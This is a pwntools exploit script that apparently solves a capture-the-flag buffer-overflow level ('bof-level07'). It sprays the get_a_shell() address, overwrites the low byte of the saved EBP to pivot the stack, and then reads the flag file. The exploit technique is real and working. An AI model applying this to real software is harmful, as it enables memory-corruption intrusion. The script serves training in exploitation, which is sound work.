from pwn import *

DEBUG = False # flag to swap between development mode and final execution

elf = ELF("./bof-level07")

# crash the program!
io = elf.process(env={}, setuid=False) # setuid False is necessary to dump a core file
crashing_payload = cyclic(128)
io.sendline(crashing_payload)
io.wait() # wait for the program to terminal
core = io.corefile
buffer_address = core.stack.find(crashing_payload) # find the payload on the stack in the core dump

if DEBUG:
  context.terminal = ["tmux", "splitw", "-h"]
  context.log_level = "DEBUG"
  io = elf.debug(env={})
else:
  io = elf.process(env={})

# exploit the program!

# First fill the buffer with many copies of the get_a_shell() address.
# Then overwrite just the lowest byte of saved EBP
# so that EBP now points back into the buffer.
# When the program executes
# it pivots into the controlled buffer and
# lands on one of the get_a_shell() addresses.

addr_get_a_shell = p32(elf.symbols['get_a_shell'])

buf = io.recvline()

payload = addr_get_a_shell * 35
payload += b"\x78"

io.sendline(payload)
io.sendline(b"")

# get the flag
# io.interactive()

sleep(0.5)

io.sendline(b"cat flag")
import re
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
